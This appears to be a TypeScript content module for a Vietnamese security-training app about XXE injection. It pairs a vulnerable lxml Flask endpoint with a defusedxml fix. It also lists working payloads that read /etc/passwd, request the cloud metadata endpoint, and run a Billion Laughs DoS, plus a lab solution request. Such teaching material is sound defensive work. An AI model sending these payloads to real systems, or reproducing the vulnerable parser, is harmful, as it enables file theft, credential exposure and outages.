import { VulnModule } from "../vulnerabilities";

export const xxe: VulnModule = {
  id: "xxe",
  title: "XML External Entity (XXE)",
  icon: "FileKey",
  category: "Injection",
  severity: "High",
  owaspRef: "A05:2021 - Security Misconfiguration",
  description:
    "XXE xảy ra khi XML input chứa tham chiếu đến external entity được xử lý bởi XML parser cấu hình yếu. Có thể dẫn đến đọc file, SSRF, và DoS.",
  howItWorks: `XML cho phép định nghĩa "entities" - biến đặc biệt có thể tham chiếu đến external resources:

<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>&xxe;</root>

Khi XML parser xử lý, &xxe; được thay thế bằng nội dung /etc/passwd.`,
  impact: [
    "Đọc file hệ thống",
    "SSRF (Server-Side Request Forgery)",
    "Denial of Service (Billion Laughs attack)",
    "Port scanning internal network",
    "Remote Code Execution (trong một số trường hợp)",
  ],
  prevention: [
    "Disable DTD processing",
    "Disable external entities",
    "Sử dụng JSON thay vì XML nếu có thể",
    "Cập nhật XML parsers",
    "Input validation",
  ],
  examples: [
    {
      title: "XML Parser",
      vulnerableCode: `from lxml import etree

@app.route('/api/xml', methods=['POST'])
def parse_xml():
    xml_data = request.data
    # ❌ DTD and external entities enabled
    parser = etree.XMLParser()
    tree = etree.fromstring(xml_data, parser)
    return etree.tostring(tree).decode()`,
      secureCode: `from lxml import etree
from defusedxml import ElementTree

@app.route('/api/xml', methods=['POST'])
def parse_xml():
    xml_data = request.data
    # ✅ Use defusedxml - blocks DTD, entities
    try:
        tree = ElementTree.fromstring(xml_data)
        return etree.tostring(tree).decode()
    except ElementTree.ParseError:
        return 'Invalid XML', 400`,
      explanation:
        "defusedxml blocks DTD processing và external entities by default, ngăn chặn XXE attacks.",
      exploitExample: `# Read file
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<data>&xxe;</data>

# SSRF
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">
]>
<data>&xxe;</data>

# Billion Laughs DoS
<?xml version="1.0"?>
<!DOCTYPE lolz [
  <!ENTITY lol "lol">
  <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;">
  <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;">
  <!ENTITY lol4 "&lol3;&lol3;&lol3;&lol3;&lol3;">
]>
<data>&lol4;</data>`,
    },
  ],
  relatedTools: ["Burp Suite", "XXEinjector", "OWASP ZAP"],
  labs: [
    {
      id: "xxe-lab-1",
      title: "XXE Lab 1: XXE File Read",
      difficulty: "Intermediate",
      category: "XXE",
      description: "Khai thác XXE trong API endpoint nhận XML input.",
      objective: "Đọc /etc/passwd thông qua XXE.",
      hints: [
        "Gửi XML payload với DOCTYPE declaration",
        "Định nghĩa external entity trỏ đến file:///etc/passwd",
        "Reference entity trong XML body",
      ],
      solution: `POST /api/xml
Content-Type: application/xml

<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<data>&xxe;</data>`,
      tools: ["Burp Suite", "curl"],
      steps: [
        "Identify XML-accepting endpoint",
        "Send normal XML request",
        "Add DOCTYPE with external entity",
        "Reference entity in body",
        "Read response for file contents",
      ],
    },
  ],
  references: [
    {
      title: "OWASP XXE",
      url: "https://owasp.org/www-community/vulnerabilities/XML_External_Entity_(XXE)_Processing",
    },
    {
      title: "PortSwigger XXE",
      url: "https://portswigger.net/web-security/xxe",
    },
  ],
};
